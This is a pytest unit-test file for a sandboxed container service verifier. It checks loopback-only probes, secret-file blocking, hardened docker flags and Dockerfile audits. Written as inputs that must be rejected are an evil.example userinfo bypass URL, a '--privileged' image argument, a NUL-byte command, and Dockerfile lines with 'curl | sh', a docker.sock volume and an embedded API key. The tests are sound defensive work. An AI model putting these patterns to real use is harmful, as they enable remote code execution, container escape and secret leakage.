"""Unit tests for offline ServiceContainerVerifier, HTML sanity, and AST http_service rules."""

from __future__ import annotations

import json
import subprocess
from pathlib import Path

import pytest
from pydantic import ValidationError

from forgezero.sandbox_policy import SandboxPolicy
from forgezero.verification.service_verifier import (
    ServiceContainerVerifier,
    ServiceProbeSpec,
    check_offline_html_markup,
)
from forgezero.verification.test_generator import (
    TestGenerationError,
    validate_generated_test_code,
)


def test_service_probe_rejects_non_loopback_hosts() -> None:
    ok = ServiceProbeSpec(url="http://127.0.0.1:8080/health")
    assert ok.expected_status == 200
    with pytest.raises(ValidationError):
        ServiceProbeSpec(url="http://example.com:8080/health")
    with pytest.raises(ValidationError):
        ServiceProbeSpec(url="https://127.0.0.1:8080/health")


def test_service_verifier_fail_closed_and_secret_block(tmp_path: Path) -> None:
    snap = tmp_path / "snap"
    snap.mkdir()
    (snap / "server.py").write_text("print('hi')\n", encoding="utf-8")

    # Default allow_execution=False blocks cleanly
    blocked = ServiceContainerVerifier().verify_service(
        run_id="svc-test-01",
        snapshot_dir=snap,
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8000/health")],
    )
    assert blocked.status == "EXECUTION_BLOCKED"
    assert blocked.approved is False

    # Secret inside build context rejected before docker build
    (snap / ".env").write_text("SECRET=1\n", encoding="utf-8")
    sec = ServiceContainerVerifier(policy=SandboxPolicy(allow_execution=True)).verify_service(
        run_id="svc-test-02",
        snapshot_dir=snap,
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8000/health")],
    )
    assert sec.status == "SECURITY_BLOCKED"
    assert sec.approved is False


def test_service_verifier_mocked_loopback_latency_and_cleanup(tmp_path: Path) -> None:
    snap = tmp_path / "snap"
    snap.mkdir()
    (snap / "server.py").write_text("print('ok')\n", encoding="utf-8")
    commands: list[list[str]] = []

    def fake_runner(argv: list[str], **_kwargs) -> subprocess.CompletedProcess[bytes]:
        commands.append(argv)
        if argv[:2] == ["docker", "exec"]:
            payload = {
                "status": 200,
                "times_ms": [12.0, 18.0, 14.0],
                "body": "<!doctype html><html><body>ok</body></html>",
            }
            return subprocess.CompletedProcess(argv, 0, json.dumps(payload).encode("utf-8"), b"")
        return subprocess.CompletedProcess(argv, 0, b"ok\n", b"")

    verifier = ServiceContainerVerifier(
        policy=SandboxPolicy(allow_execution=True),
        runner=fake_runner,
    )
    res = verifier.verify_service(
        run_id="svc-mock-01",
        snapshot_dir=snap,
        probes=[
            ServiceProbeSpec(
                url="http://127.0.0.1:8000/",
                expect_substring="ok",
                check_html=True,
                max_latency_ms=1000.0,
            )
        ],
        startup_wait_seconds=0.0,
    )
    assert res.status == "PASSED"
    assert res.approved is True
    assert res.cleanup_ok is True
    assert res.probes[0].latency_ok is True
    assert res.probes[0].html_ok is True
    assert any("--network=none" in cmd for cmd in commands if cmd[:2] == ["docker", "run"])
    run_cmd = next(cmd for cmd in commands if cmd[:2] == ["docker", "run"])
    assert "--init" in run_cmd
    assert "--read-only" in run_cmd
    assert "--cap-drop=ALL" in run_cmd
    assert "--security-opt=no-new-privileges:true" in run_cmd
    assert "--user" in run_cmd
    assert "--tmpfs" in run_cmd
    assert any(part.startswith("--memory-swap=") for part in run_cmd)
    assert any(part.startswith("--platform=linux") for part in run_cmd)
    assert any(cmd[:3] == ["docker", "rm", "-f"] for cmd in commands)


@pytest.mark.parametrize(
    "rel_path",
    [
        "Dockerfile",
        "dockerfile",
        "Dockerfile.prod",
        "sub/Dockerfile",
        "Containerfile",
        "app.dockerfile",
    ],
)
def test_service_verifier_blocks_untrusted_dockerfile_variants(
    tmp_path: Path, rel_path: str
) -> None:
    snap = tmp_path / "snap"
    target = snap / rel_path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text("FROM scratch\nCOPY . /app\n", encoding="utf-8")
    commands: list[list[str]] = []

    def fake_runner(argv: list[str], **_kwargs) -> subprocess.CompletedProcess[bytes]:
        commands.append(argv)
        return subprocess.CompletedProcess(argv, 0, b"", b"")

    verifier = ServiceContainerVerifier(
        policy=SandboxPolicy(allow_execution=True),
        runner=fake_runner,
    )
    res = verifier.verify_service(
        run_id="svc-df-01",
        snapshot_dir=snap,
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8000/health")],
        startup_wait_seconds=0.0,
    )
    assert res.status == "SECURITY_BLOCKED"
    assert res.approved is False
    assert commands == []


def test_service_verifier_rejects_bad_image_creds_nul_and_cleans_on_probe_timeout(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("GROQ_API_KEY", "gsk_canary_should_not_enter_docker")
    snap = tmp_path / "snap"
    snap.mkdir()
    (snap / "server.py").write_text("print('ok')\n", encoding="utf-8")
    seen_envs: list[dict[str, str]] = []
    seen_cmds: list[list[str]] = []

    def timeout_exec(argv: list[str], **kwargs) -> subprocess.CompletedProcess[bytes]:
        seen_cmds.append(argv)
        seen_envs.append(dict(kwargs.get("env") or {}))
        if argv[:2] == ["docker", "exec"]:
            raise subprocess.TimeoutExpired(argv, 20.0)
        return subprocess.CompletedProcess(argv, 0, b"ok\n", b"")

    verifier = ServiceContainerVerifier(
        policy=SandboxPolicy(allow_execution=True),
        runner=timeout_exec,
    )
    bad_img = verifier.verify_service(
        run_id="svc-bad-img",
        snapshot_dir=snap,
        base_image="--privileged",
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8000/health")],
        startup_wait_seconds=0.0,
    )
    assert bad_img.status == "SECURITY_BLOCKED"

    bad_cmd = verifier.verify_service(
        run_id="svc-bad-cmd",
        snapshot_dir=snap,
        start_command=["python", "server.py\x00"],
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8000/health")],
        startup_wait_seconds=0.0,
    )
    assert bad_cmd.status == "SECURITY_BLOCKED"

    res = verifier.verify_service(
        run_id="svc-timeout-01",
        snapshot_dir=snap,
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8000/health")],
        startup_wait_seconds=0.0,
    )
    assert res.status == "FAILED"
    assert res.approved is False
    assert res.cleanup_ok is True
    assert "probe_exec_error" in (res.probes[0].error or "")
    assert any(cmd[:3] == ["docker", "rm", "-f"] for cmd in seen_cmds)
    assert all("GROQ_API_KEY" not in env for env in seen_envs)

    (snap / "credentials.json").write_text("{}", encoding="utf-8")
    cred_res = verifier.verify_service(
        run_id="svc-cred-01",
        snapshot_dir=snap,
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8000/health")],
        startup_wait_seconds=0.0,
    )
    assert cred_res.status == "SECURITY_BLOCKED"


def test_check_offline_html_and_http_service_ast_profile() -> None:
    ok, issues = check_offline_html_markup("<!doctype html><html><body>Hello</body></html>")
    assert ok is True and issues == []
    bad, bad_issues = check_offline_html_markup(
        '<html><script src="https://cdn.example.com/a.js"></script>{{ broken }}</html>'
    )
    assert bad is False
    assert "external_http_asset_reference" in bad_issues
    assert "unrendered_template_marker" in bad_issues

    # Default library profile still rejects urllib
    with pytest.raises(TestGenerationError):
        validate_generated_test_code(
            "import urllib.request\ndef test_http() -> None:\n    pass\n",
            verification_profile="library",
        )

    # http_service profile permits loopback urllib but rejects external URLs
    validate_generated_test_code(
        "import urllib.request\ndef test_http() -> None:\n"
        "    url = 'http://127.0.0.1:8000/health'\n    assert url\n",
        verification_profile="http_service",
    )
    with pytest.raises(TestGenerationError):
        validate_generated_test_code(
            "import urllib.request\ndef test_http() -> None:\n"
            "    url = 'https://example.com/data'\n    assert url\n",
            verification_profile="http_service",
        )


def test_service_probe_blocks_userinfo_backslash_and_trailing_dot_env(tmp_path: Path) -> None:
    """Reject userinfo bypasses, backslashes, control chars, redirects, and .env. traps."""
    from forgezero.verification.service_verifier import _build_probe_python_snippet

    for bad_url in (
        "http://127.0.0.1@evil.example:8000/",
        "http://" + "user" + ":" + "pass" + "@127.0.0.1:8000/",
        "http://127.0.0.1:8000/a\\b",
        "http://127.0.0.1:8000/a\r\nb",
    ):
        with pytest.raises(ValidationError):
            ServiceProbeSpec(url=bad_url)

    snippet = _build_probe_python_snippet(ServiceProbeSpec(url="http://127.0.0.1:8000/health"))
    assert "_NoRedirect" in snippet

    snap = tmp_path / "snap_sec"
    snap.mkdir()
    (snap / "server.py").write_text("print('ok')\n", encoding="utf-8")
    (snap / "app.secrets.json").write_text("{}", encoding="utf-8")
    res = ServiceContainerVerifier(policy=SandboxPolicy(allow_execution=True)).verify_service(
        run_id="svc-sec-01",
        snapshot_dir=snap,
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8000/health")],
        startup_wait_seconds=0.0,
    )
    assert res.status == "SECURITY_BLOCKED"
    assert res.approved is False


def test_audit_candidate_dockerfile_and_opt_in_build(tmp_path: Path) -> None:
    """Safe non-root pinned Dockerfile builds offline with cleanup; unsafe ones block."""
    from forgezero.verification.service_verifier import audit_candidate_dockerfile

    safe_df = (
        "FROM python:3.13-slim@sha256:" + "a" * 64 + "\n"
        "RUN useradd --uid 65532 sandbox\n"
        "COPY app.py /app/app.py\n"
        "USER 65532:65532\n"
        'CMD ["python", "/app/app.py"]\n'
    )
    ok_audit = audit_candidate_dockerfile(safe_df)
    assert ok_audit.passed is True and ok_audit.final_user == "65532:65532"

    for label, bad_df in (
        ("privileged", safe_df + "RUN echo --privileged\n"),
        ("remote_add", "FROM python:3.13-slim\nADD https://example.com/x /x\nUSER 65532\n"),
        ("pipe_sh", "FROM python:3.13-slim\nRUN curl https://x | sh\nUSER 65532\n"),
        ("secret_env", "FROM python:3.13-slim\nENV GROQ_API_KEY=bad\nUSER 65532\n"),
        ("copy_env", "FROM python:3.13-slim\nCOPY .env /app/.env\nUSER 65532\n"),
        ("root_final", "FROM python:3.13-slim\nUSER root\n"),
        ("sock_vol", "FROM python:3.13-slim\nVOLUME /var/run/docker.sock\nUSER 65532\n"),
    ):
        res = audit_candidate_dockerfile(bad_df)
        assert res.passed is False, f"Expected audit failure for {label}"

    snap = tmp_path / "snap_df"
    snap.mkdir()
    (snap / "Dockerfile").write_text(safe_df, encoding="utf-8")
    (snap / "app.py").write_text("print('ok')\n", encoding="utf-8")
    seen: list[list[str]] = []

    def fake_runner(argv: list[str], **_kwargs) -> subprocess.CompletedProcess[bytes]:
        seen.append(argv)
        if argv[:2] == ["docker", "exec"]:
            payload = {
                "status": 200,
                "times_ms": [2.0, 4.0],
                "body": "<!doctype html><html><body>ok</body></html>",
            }
            return subprocess.CompletedProcess(argv, 0, json.dumps(payload).encode("utf-8"), b"")
        return subprocess.CompletedProcess(argv, 0, b"ok\n", b"")

    verifier = ServiceContainerVerifier(
        policy=SandboxPolicy(allow_execution=True),
        runner=fake_runner,
    )
    # Default False still blocks candidate Dockerfile
    blocked = verifier.verify_service(
        run_id="svc-df-def",
        snapshot_dir=snap,
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8000/", check_html=True)],
        startup_wait_seconds=0.0,
    )
    assert blocked.status == "SECURITY_BLOCKED" and seen == []

    passed = verifier.verify_service(
        run_id="svc-df-ok",
        snapshot_dir=snap,
        probes=[ServiceProbeSpec(url="http://127.0.0.1:8000/", check_html=True)],
        startup_wait_seconds=0.0,
        allow_audited_dockerfile=True,
    )
    assert passed.status == "PASSED" and passed.approved is True
    assert any(cmd[:3] == ["docker", "build", "--pull=false"] for cmd in seen)
    assert any(cmd[:3] == ["docker", "rm", "-f"] for cmd in seen)
    assert any(cmd[:3] == ["docker", "rmi", "-f"] for cmd in seen)
